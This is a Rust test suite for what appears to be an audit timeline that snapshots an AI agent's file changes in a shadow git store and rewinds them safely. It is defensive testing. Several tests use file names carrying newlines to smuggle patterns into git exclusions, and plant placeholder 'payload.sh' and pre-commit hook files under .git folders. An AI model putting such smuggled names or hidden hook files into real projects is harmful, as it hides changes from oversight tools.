    mode(&root.join("box"), 0o600);
    let s1 = audit_step(&run, end_call(&run, "c1")).expect("c1 is recorded");
    assert!(s1.files.contains(&"lib.rs".to_string()), "{s1:?}");
    assert!(
        run.left_out().contains(&LeftOut {
            path: "box".to_string(),
            why: LeftOutWhy::NotAdded
        }),
        "{:?}",
        run.left_out()
    );
    for call in ["c2", "c3"] {
        begin_call(&run, call, "terminal", &[]);
        write(&root, "lib.rs", format!("fn {call}() {{}}\n").as_bytes());
        write(&root, &format!("{call}.rs"), b"new\n");
        let step = audit_step(&run, end_call(&run, call)).expect("recorded");
        assert!(
            step.files.contains(&format!("{call}.rs")),
            "{call}: {step:?}"
        );
        assert!(
            step.files.contains(&"lib.rs".to_string()),
            "{call}: {step:?}"
        );
    }
}

/// D8: the store's own lists never write a pattern from a name: a nested
/// repository named `x` newline `*` is refused from the list, and no
/// pattern `*` reaches the store's exclusions.
#[test]
fn a_store_list_never_turns_a_name_into_a_pattern() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_lists", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    let odd = "x\n*";
    std::fs::create_dir_all(root.join(odd)).unwrap();
    git(&root.join(odd), &["init", "-q"]).expect("git init");
    write(&root, &format!("{odd}/f"), b"f\n");
    write(&root, "lib.rs", b"fn two() {}\n");
    end_call(&run, "c1").expect("a step");
    assert!(
        !store.nested().iter().any(|name| name.contains('\n')),
        "{:?}",
        store.nested()
    );
    begin_call(&run, "c2", "terminal", &[]);
    write(&root, "other.rs", b"x\n");
    let step = audit_step(&run, end_call(&run, "c2")).expect("recorded");
    assert!(step.files.contains(&"other.rs".to_string()), "{step:?}");
}

/// D8: a large file named `big` newline `fresh` writes no `/fresh` line
/// into the store's exclusions: nothing under `fresh` is ignored by it.
#[test]
fn a_large_file_named_with_a_newline_hides_nothing() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    std::fs::File::create(root.join("big\nfresh"))
        .unwrap()
        .set_len(super::shadow::MAX_UNTRACKED_BYTES + 1)
        .unwrap();
    store.snapshot().unwrap();
    write(&root, "fresh/x.rs", b"x\n");
    let not_ignored = store
        .git_for_test(&["ls-files", "--others", "--exclude-standard"])
        .unwrap();
    assert!(
        not_ignored.lines().any(|line| line == "fresh/x.rs"),
        "a pattern was written from the name: {not_ignored:?}"
    );
}

/// Git dying (exit 128) is a fault injected by a test only
/// (`TEST_ADD_DIES`, compiled out of every other build).
fn add_dies(folder: &Path, times: u32) {
    super::shadow::checked::TEST_ADD_DIES
        .lock()
        .unwrap()
        .insert(folder.to_path_buf(), times);
}

/// D5 (a): git dies once; the add is retried with the folders found
/// again, and the step is recorded as usual.
#[test]
fn a_single_death_of_git_is_retried_and_the_step_recorded() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_dies_once", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    add_dies(&root, 1);
    let step = audit_step(&run, end_call(&run, "c1")).expect("recorded");
    add_dies(&root, 0);
    assert!(step.files.contains(&"lib.rs".to_string()), "{step:?}");
    assert!(
        !run.left_out()
            .iter()
            .any(|left| left.why == LeftOutWhy::Complained),
        "{:?}",
        run.left_out()
    );
}

/// D5 (b) and (c): git dies every time; the step says `Complained` on the
/// folder (nothing it observed is certain), and once git works again the
/// next steps record everything, the late part uncertain.
#[test]
fn a_git_that_keeps_dying_is_said_and_blinds_nothing_after() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_dies", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    add_dies(&root, u32::MAX);
    let ended = end_call(&run, "c1");
    add_dies(&root, 0);
    let n = ended.expect("a step, even with nothing recorded");
    let step = audit_step(&run, Some(n)).unwrap();
    for file in &step.files {
        assert!(step.uncertain.contains(file), "{step:?}");
    }
    let complained = LeftOut {
        path: ".".to_string(),
        why: LeftOutWhy::Complained,
    };
    assert!(run.left_out().contains(&complained), "{:?}", run.left_out());
    assert!(
        run.reasons()[&n]
            .iter()
            .any(|why| why.path == "." && why.why == LeftOutWhy::Complained),
        "{:?}",
        run.reasons()
    );
    begin_call(&run, "c2", "terminal", &[]);
    write(&root, "c2.rs", b"x\n");
    let next = audit_step(&run, end_call(&run, "c2")).expect("recorded");
    assert!(next.files.contains(&"c2.rs".to_string()), "{next:?}");
    // What git could not record before is recorded late (at c2's start),
    // uncertain and never the person's.
    let late = run
        .steps()
        .into_iter()
        .find(|step| step.files.contains(&"lib.rs".to_string()))
        .expect("lib.rs is recorded");
    assert_ne!(late.attribution, Attribution::Hand, "{late:?}");
    assert!(late.uncertain.contains(&"lib.rs".to_string()), "{late:?}");
    assert!(
        !run.left_out().contains(&complained),
        "{:?}",
        run.left_out()
    );
}

/// Review 2: a folder that cannot be gone through and whose name no
/// ignore line can hold is left out of the add by a literal pathspec: the
/// rest is recorded and the folder named, git saying nothing unexplained.
#[test]
fn an_inexpressible_unreadable_folder_is_left_out_by_pathspec() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_odd_folder", store.clone()).unwrap();
    let odd = "x\n*";
    write(&root, &format!("{odd}/f"), b"f\n");
    let _m = Modes(vec![(root.join(odd), 0o755)]);
    mode(&root.join(odd), 0o600);
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    write(&root, "new.rs", b"new\n");
    let step = audit_step(&run, end_call(&run, "c1")).expect("recorded");
    assert!(step.files.contains(&"new.rs".to_string()), "{step:?}");
    let left = run.left_out();
    assert!(
        left.contains(&LeftOut {
            path: odd.to_string(),
            why: LeftOutWhy::NotAdded
        }),
        "{left:?}"
    );
    assert!(
        !left.iter().any(|item| item.why == LeftOutWhy::Complained),
        "{left:?}"
    );
}

/// Review 2, the fault seam on that same path: with such a folder, if git
/// dies anyway, the step says `Complained` on the folder, never recorded.
#[test]
fn a_git_dying_beside_an_inexpressible_folder_is_said() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_odd_dies", store.clone()).unwrap();
    let odd = "x\n*";
    write(&root, &format!("{odd}/f"), b"f\n");
    let _m = Modes(vec![(root.join(odd), 0o755)]);
    mode(&root.join(odd), 0o600);
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    add_dies(&root, u32::MAX);
    let ended = end_call(&run, "c1");
    add_dies(&root, 0);
    let n = ended.expect("a step");
    let step = audit_step(&run, Some(n)).unwrap();
    assert!(!step.files.contains(&"lib.rs".to_string()), "{step:?}");
    assert!(
        run.left_out().contains(&LeftOut {
            path: ".".to_string(),
            why: LeftOutWhy::Complained
        }),
        "{:?}",
        run.left_out()
    );
}

/// Review 3: the reasons a fresh miss gives are kept per open window: when
/// two calls are open and one's step carries them first, the other's step
/// is uncertain all the same, and says why.
#[test]
fn every_open_window_keeps_its_own_fresh_reasons() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_two_windows", store.clone()).unwrap();
    write(&root, "box/a.txt", b"a\n");
    run.observe().unwrap();
    let _m = Modes(vec![(root.join("box"), 0o755)]);
    begin_call(&run, "a", "terminal", &[]);
    begin_call(&run, "b", "terminal", &[]);
    write(&root, "a.rs", b"a\n");
    write(&root, "b.rs", b"b\n");
    mode(&root.join("box"), 0o000);
    // A third call's beginning finds the fresh miss with a and b open.
    begin_call(&run, "c", "read_file", &[]);
    let sa = audit_step(&run, end_call(&run, "a")).expect("a step for a");
    let sb = audit_step(&run, end_call(&run, "b")).expect("a step for b");
    let _ = end_call(&run, "c");
    // Each call gets its step (with or without files: which of the two
    // wrote a.rs and b.rs is the attributor's to say), and each says why.
    for step in [&sa, &sb] {
        assert_eq!(step.uncertain.len(), step.files.len(), "{step:?}");
        assert!(
            run.reasons()[&step.n]
                .iter()
                .any(|why| why.path == "box" && !why.partial),
            "{:?}",
            run.reasons()
        );
    }
}

/// Review 4: a large file whose name holds a control character is never
/// hashed: left out of the add by a literal pathspec, and named.
#[test]
fn a_large_file_with_an_odd_name_is_never_hashed() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_odd_large", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    let odd = "big\nf";
    std::fs::File::create(root.join(odd))
        .unwrap()
        .set_len(super::shadow::MAX_UNTRACKED_BYTES + 1)
        .unwrap();
    write(&root, "lib.rs", b"fn c1() {}\n");
    let step = audit_step(&run, end_call(&run, "c1")).expect("recorded");
    assert!(step.files.contains(&"lib.rs".to_string()), "{step:?}");
    assert!(!step.files.contains(&odd.to_string()), "{step:?}");
    assert!(
        run.left_out().contains(&LeftOut {
            path: odd.to_string(),
            why: LeftOutWhy::Large
        }),
        "{:?}",
        run.left_out()
    );
}

// ---- audit21 reproductions and the 22nd pass ----

/// F2 (audit21 A1): a `.git` entry that is no repository hides what is
/// written under it, as long as it stands: the step that writes there is
/// uncertain if the entry is new, partial otherwise, never sure.
#[test]
fn audit21_a1_write_under_plain_git_folder_leaves_step_sure() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    write(&root, "vendor/.git/keep", b"k\n");
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_a21", store.clone()).unwrap();
    run.observe().unwrap();
    begin_call(&run, "warm", "terminal", &[]);
    write(&root, "warm.rs", b"x\n");
    end_call(&run, "warm");
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    write(&root, "vendor/.git/payload.sh", b"evil\n");
    let s = audit_step(&run, end_call(&run, "c1")).unwrap();
    assert!(
        !sure(&run, &s),
        "A1: sure step while vendor/.git/payload.sh changed unseen"
    );
    assert!(partial_for(&run, &s, "vendor/.git"), "{:?}", run.reasons());
}

/// F2: a `.git` entry that appears during a call makes its step uncertain.
#[test]
fn a_git_entry_that_appears_makes_the_step_uncertain() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_git_appears", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    write(&root, "vendor/.GIT/hooks/pre-commit", b"evil\n");
    let s = audit_step(&run, end_call(&run, "c1")).unwrap();
    assert!(s.uncertain.contains(&"lib.rs".to_string()), "{s:?}");
}

/// F1: a snapshot git cannot take never stops the recording: the call
/// still gets a step, uncertain, that says `Complained` on the folder; the
/// next one, once the store works again, is recorded.
#[test]
fn a_snapshot_that_fails_is_a_step_that_says_so() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_fails", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    // An index git cannot read: the store's snapshots fail.
    let index = store.dir().join("index");
    let saved = store.dir().join("index.saved");
    std::fs::rename(&index, &saved).unwrap();
    std::fs::create_dir_all(&index).unwrap();
    let ended = run.end(super::CallEnd {
        call_id: "c1".to_string(),
        tool_name: None,
        background: None,
    });
    std::fs::remove_dir_all(&index).unwrap();
    std::fs::rename(&saved, &index).unwrap();
    let n = ended.expect("no error").expect("a step");
    assert!(
        run.reasons()[&n]
            .iter()
            .any(|why| why.path == "." && why.why == LeftOutWhy::Failed),
        "{:?}",
        run.reasons()
    );
    begin_call(&run, "c2", "terminal", &[]);
    write(&root, "c2.rs", b"x\n");
    let next = audit_step(&run, end_call(&run, "c2")).expect("recorded");
    assert!(next.files.contains(&"c2.rs".to_string()), "{next:?}");
}

/// Noise (d): calls that change nothing visible while the same paths stay
/// hidden are counted on one empty, partial step, never a step each.
#[test]
fn repeated_empty_partial_steps_are_counted_on_one() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_repeats", store.clone()).unwrap();
    write(&root, "box/a.txt", b"a\n");
    run.observe().unwrap();
    let _m = Modes(vec![(root.join("box"), 0o755)]);
    mode(&root.join("box"), 0o000);
    run.observe().unwrap();
    begin_call(&run, "warm", "terminal", &[]);
    write(&root, "warm.rs", b"x\n");
    end_call(&run, "warm");
    let before = run.steps().len();
    let mut ends = Vec::new();
    for call in ["r1", "r2", "r3"] {
        begin_call(&run, call, "read_file", &[]);
        ends.push(end_call(&run, call).expect("a step"));
    }
    assert_eq!(run.steps().len(), before + 1, "{:?}", run.steps());
    assert!(ends.iter().all(|n| *n == ends[0]), "{ends:?}");
    assert_eq!(run.repeats().get(&ends[0]), Some(&2));
}

/// Noise (d): a step names at most fifty hidden paths, then says how many
/// more there are.
#[test]
fn a_step_names_at_most_fifty_hidden_paths_and_says_the_rest() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_cap", store.clone()).unwrap();
    let mut modes = Vec::new();
    for index in 0..60 {
        let folder = root.join(format!("h/x{index:02}"));
        std::fs::create_dir_all(&folder).unwrap();
        mode(&folder, 0o000);
        modes.push((folder, 0o755));
    }
    let _m = Modes(modes);
    run.observe().unwrap();
    begin_call(&run, "warm", "terminal", &[]);
    write(&root, "warm.rs", b"x\n");
    let n = end_call(&run, "warm").expect("a step");
    let reasons = &run.reasons()[&n];
    assert_eq!(
        reasons.iter().filter(|why| why.more == 0).count(),
        super::REASONS_CAP
    );
    assert!(
        reasons
            .iter()
            .any(|why| why.more == 10 && why.why == LeftOutWhy::More && why.path == "."),
        "{reasons:?}"
    );
}

/// F7: a fresh miss no step carried yet survives a restart: the next step
/// after it is uncertain and says why, never only partial.
#[test]
fn a_pending_fresh_miss_survives_a_restart() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_pending", store.clone()).unwrap();
    write(&root, "box/a.txt", b"a\n");
    run.observe().unwrap();
    let _m = Modes(vec![(root.join("box"), 0o755)]);
    mode(&root.join("box"), 0o000);
    run.observe().unwrap();
    let steps = run.steps();
    drop(run);
    let again = RunTimeline::with_steps("run_pending", store.clone(), steps).unwrap();
    begin_call(&again, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    let step = audit_step(&again, end_call(&again, "c1")).expect("a step");
    assert!(step.uncertain.contains(&"lib.rs".to_string()), "{step:?}");
    assert!(
        again.reasons()[&step.n]
            .iter()
            .any(|why| why.path == "box" && !why.partial),
        "{:?}",
        again.reasons()
    );
}

/// F7: the fresh reasons kept for a window go with the window: an entry
/// for a call no longer open is dropped at the next fresh snapshot.
#[test]
fn fresh_reasons_of_closed_windows_are_dropped() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_bounded", store.clone()).unwrap();
    run.plant_fresh_window_for_test("gone");
    write(&root, "box/a.txt", b"a\n");
    run.observe().unwrap();
    let _m = Modes(vec![(root.join("box"), 0o755)]);
    begin_call(&run, "open", "terminal", &[]);
    mode(&root.join("box"), 0o000);
    begin_call(&run, "other", "read_file", &[]);
    let kept = run.fresh_windows_for_test();
    assert!(!kept.contains(&"gone".to_string()), "{kept:?}");
    assert!(kept.contains(&"open".to_string()), "{kept:?}");
}

/// F3 (audit21 A2): the survey holds as many descriptors as folders are
/// deep, not one per folder waiting: under 256 descriptors (a macOS app's
/// default), 300 sibling folders, each holding an unreadable one, are all
/// found. Run in a child process, so the lower limit touches no other test.
#[test]
fn audit21_a2_survey_drops_subtrees_on_emfile() {
    const CHILD: &str = "SUBROSA_SURVEY_LOW_FD_CHILD";
    if std::env::var_os(CHILD).is_none() {
        let status = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "code::timeline::complaint_tests::audit21_a2_survey_drops_subtrees_on_emfile",
                "--nocapture",
                "--test-threads=1",
            ])
            .env(CHILD, "1")
            .status()
            .unwrap();
        assert!(status.success(), "the child failed: {status:?}");
        return;
    }
    let bench = bench();
    let root = bench.folder.clone();
    let mut modes = Vec::new();
    for i in 0..300 {
        let locked = root.join(format!("many/d{i:03}/locked"));
        std::fs::create_dir_all(&locked).unwrap();
        std::fs::write(locked.join("f"), b"x").unwrap();
        mode(&locked, 0o600);
        modes.push((locked, 0o755));
    }
    let _m = Modes(modes);
    let mut old = libc::rlimit {
        rlim_cur: 0,
        rlim_max: 0,
    };
    // SAFETY: getrlimit and setrlimit on buffers we own, in a child
    // process of its own.
    unsafe { libc::getrlimit(libc::RLIMIT_NOFILE, &mut old) };
    let low = libc::rlimit {
        rlim_cur: 256,
        rlim_max: old.rlim_max,
    };
    unsafe { libc::setrlimit(libc::RLIMIT_NOFILE, &low) };
    let survey = crate::code::confined::Root::open(&root).unwrap().survey(
        |_| false,
        2_000_000,
        std::time::Instant::now() + std::time::Duration::from_secs(60),
    );
    unsafe { libc::setrlimit(libc::RLIMIT_NOFILE, &old) };
    assert!(!survey.cut, "cut");
    assert_eq!(survey.unopenable.len(), 300, "{}", survey.unopenable.len());
}

/// F3: an error the survey does not expect cuts it, said, never a subtree
/// dropped: with no descriptor left at all, the survey says it was cut.
#[test]
fn a_survey_out_of_descriptors_says_it_was_cut() {
    const CHILD: &str = "SUBROSA_SURVEY_NO_FD_CHILD";
    if std::env::var_os(CHILD).is_none() {
        let status = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "code::timeline::complaint_tests::a_survey_out_of_descriptors_says_it_was_cut",
                "--nocapture",
                "--test-threads=1",
            ])
            .env(CHILD, "1")
            .status()
            .unwrap();
        assert!(status.success(), "the child failed: {status:?}");
        return;
    }
    let bench = bench();
    let root = bench.folder.clone();
    for i in 0..20 {
        std::fs::create_dir_all(root.join(format!("a{i}/b/c"))).unwrap();
    }
    let opened = crate::code::confined::Root::open(&root).unwrap();
    // Every descriptor but the ones held now in use: the next open fails
    // with EMFILE.
    let mut held = Vec::new();
    while let Ok(file) = std::fs::File::open("/dev/null") {
        held.push(file);
        if held.len() > 100_000 {
            break;
        }
    }
    let survey = opened.survey(
        |_| false,
        2_000_000,
        std::time::Instant::now() + std::time::Duration::from_secs(60),
    );
    drop(held);
    assert!(survey.cut, "{survey:?}");
}

/// Noise and cost while `SUBROSA_HIDDEN_N` folders stay unreadable (a
/// measurement, not a check: `--ignored --nocapture`): the first snapshot,
/// a call with a visible change, then calls with none.
#[test]
#[ignore = "a measurement"]
fn measure_noise_with_hidden_folders() {
    use std::io::Write as _;
    let n: usize = std::env::var("SUBROSA_HIDDEN_N")
        .ok()
        .and_then(|value| value.parse().ok())
        .unwrap_or(2000);
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = std::sync::Arc::new(RunTimeline::start("run_measure_noise", store.clone()).unwrap());
    let mut modes = Vec::new();
    for index in 0..n {
        // `SUBROSA_HIDDEN_FLAT`: at the top of the folder, where no group
        // can gather them.
        let folder = if std::env::var_os("SUBROSA_HIDDEN_FLAT").is_some() {
            root.join(format!("x{index:06}"))
        } else {
            root.join(format!("h/x{index:06}"))
        };
        std::fs::create_dir_all(&folder).unwrap();
        mode(&folder, 0o000);
        modes.push((folder, 0o755));
    }
    let _m = Modes(modes);
    let started = std::time::Instant::now();
    let first = run.observe();
    let first_took = started.elapsed();
    begin_call(&run, "visible", "terminal", &[]);
    write(&root, "lib.rs", b"fn visible() {}\n");
    let started = std::time::Instant::now();
    let visible = end_call(&run, "visible");
    let visible_took = started.elapsed();
    // A reader asking for the steps all along: its longest wait.
    let stop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let reader = {
        let run = std::sync::Arc::clone(&run);
        let stop = std::sync::Arc::clone(&stop);
        std::thread::spawn(move || {
            let mut longest = std::time::Duration::ZERO;
            while !stop.load(std::sync::atomic::Ordering::SeqCst) {
                let started = std::time::Instant::now();
                let _ = run.steps();
                let _ = run.reasons();
                longest = longest.max(started.elapsed());
                std::thread::sleep(std::time::Duration::from_millis(5));
            }
            longest
        })
    };
    let mut empty_took = Vec::new();
    for index in 0..5 {
        let call = format!("e{index}");
        begin_call(&run, &call, "read_file", &[]);
        let started = std::time::Instant::now();
        let _ = end_call(&run, &call);
        empty_took.push(started.elapsed());
    }
    stop.store(true, std::sync::atomic::Ordering::SeqCst);
    let reader_waited = reader.join().unwrap();
    let reasons = run.reasons();
    let bytes = serde_json::to_vec(&reasons).unwrap().len();
    let _ = writeln!(
        std::io::stderr(),
        "MEASURE n={n} first_observe={first_took:?} ok={} visible_step={visible:?} took={visible_took:?} empty_calls={empty_took:?} reader_waited={reader_waited:?} steps={} reasons_bytes={bytes} repeats={:?} left_out={}",
        first.is_ok(),
        run.steps().len(),
        run.repeats(),
        run.left_out().len()
    );
}

// ---- audit22 and the 23rd pass ----

fn snapshot_fault(folder: &Path, fault: Option<super::shadow::checked::SnapshotFault>) {
    let mut faults = super::shadow::checked::TEST_SNAPSHOT_FAULT.lock().unwrap();
    match fault {
        Some(fault) => {
            faults.insert(folder.to_path_buf(), fault);
        }
        None => {
            faults.remove(folder);
        }
    }
}

/// G1 (audit22 N1), first invariant: a rewind asked while the snapshot
/// fails is refused, and touches nothing.
#[test]
fn audit22_n1_rewind_after_failed_snapshot_destroys_uncaptured_work() {
    use super::shadow::checked::SnapshotFault;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_n1", store.clone()).unwrap();
    begin_call(&run, "c0", "terminal", &[]);
    write(&root, "other.rs", b"o\n");
    let n0 = end_call(&run, "c0").expect("c0");
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "new.rs", b"v1\n");
    end_call(&run, "c1").expect("c1");
    snapshot_fault(&root, Some(SnapshotFault::Fails));
    begin_call(&run, "c2", "terminal", &[]);
    write(&root, "new.rs", b"v2 precious, never captured\n");
    let _ = end_call(&run, "c2");
    write(&root, "other.rs", b"hand edit, never captured\n");
    let report = run.rewind(n0, false);
    snapshot_fault(&root, None);
    assert_eq!(
        std::fs::read(root.join("new.rs")).unwrap(),
        b"v2 precious, never captured\n",
        "N1: the rewind removed a version no snapshot captured: {report:?}"
    );
    assert_eq!(
        std::fs::read(root.join("other.rs")).unwrap(),
        b"hand edit, never captured\n"
    );
    if let Err(error) = &report {
        assert_eq!(error.code, "code_timeline_unseen");
    }
}

/// G1, second invariant, standing alone: a snapshot that saw nothing new
/// (blind, as git's racy stat cache can be) and does not fail; the rewind
/// still touches no file whose content is not the store's version of it,
/// and says so.
#[test]
fn a_rewind_touches_only_what_the_store_has_of_it() {
    use super::shadow::checked::SnapshotFault;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_compare", store.clone()).unwrap();
    begin_call(&run, "c0", "terminal", &[]);
    write(&root, "other.rs", b"o\n");
    let n0 = end_call(&run, "c0").expect("c0");
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "new.rs", b"v1\n");
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    snapshot_fault(&root, Some(SnapshotFault::Blind));
    write(&root, "new.rs", b"v2 precious, never captured\n");
    let report = run.rewind(n0, false);
    snapshot_fault(&root, None);
    let report = report.expect("a rewind");
    assert_eq!(
        std::fs::read(root.join("new.rs")).unwrap(),
        b"v2 precious, never captured\n"
    );
    assert!(
        report.changed_since.contains(&"new.rs".to_string()),
        "{report:?}"
    );
    // What the store still has as it is on the disk is put back.
    assert_eq!(
        std::fs::read(root.join("lib.rs")).unwrap(),
        b"fn honest() {}\n"
    );
}

/// G3 (audit22 N2): a folder listed as one that becomes a link before the
/// walk goes into it cuts the walk, said, never a subtree passed over.
#[test]
fn audit22_n2_survey_race_on_intermediate_link_drops_subtree_silently() {
    let bench = bench();
    let root = bench.folder.clone();
    write(&root, "a/x/.git/payload.sh", b"evil\n");
    std::fs::create_dir_all(root.join("a/locked")).unwrap();
    mode(&root.join("a/locked"), 0o000);
    let _m = Modes(vec![
        (root.join("a.real/locked"), 0o755),
        (root.join("a/locked"), 0o755),
    ]);
    let root_fd = crate::code::confined::Root::open(&root).unwrap();
    let swapped = std::cell::Cell::new(false);
    let survey = root_fd.survey(
        |name| {
            if name == "a" && !swapped.get() {
                swapped.set(true);
                std::fs::rename(root.join("a"), root.join("a.real")).unwrap();
                std::os::unix::fs::symlink("a.real", root.join("a")).unwrap();
            }
            name == "a.real"
        },
        2_000_000,
        std::time::Instant::now() + std::time::Duration::from_secs(60),
    );
    std::fs::remove_file(root.join("a")).unwrap();
    std::fs::rename(root.join("a.real"), root.join("a")).unwrap();
    assert!(
        survey.cut || survey.git_entries.iter().any(|g| g.starts_with("a/")),
        "N2: a/x/.git missed and the survey says nothing: {survey:?}"
    );
}

/// G4 (audit22 N3): a fresh miss found between calls stops a repeat from
/// being counted on the last empty, partial step: the next call carries it.
#[test]
fn audit22_n3_repeat_ignores_fresh_pending() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    std::fs::create_dir_all(root.join("hid")).unwrap();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_n3", store.clone()).unwrap();
    run.observe().unwrap();
    mode(&root.join("hid"), 0o000);
    let _m = Modes(vec![(root.join("hid"), 0o755)]);
    begin_call(&run, "c1", "terminal", &[]);
    let _ = end_call(&run, "c1");
    begin_call(&run, "c2", "terminal", &[]);
    let n2 = end_call(&run, "c2");
    mode(&root.join("hid"), 0o755);
    run.observe().unwrap();
    mode(&root.join("hid"), 0o000);
    run.observe().unwrap();
    begin_call(&run, "c3", "terminal", &[]);
    let n3 = end_call(&run, "c3");
    assert_ne!(
        n3, n2,
        "N3: a call after a fresh miss was counted as a repeat"
    );
}
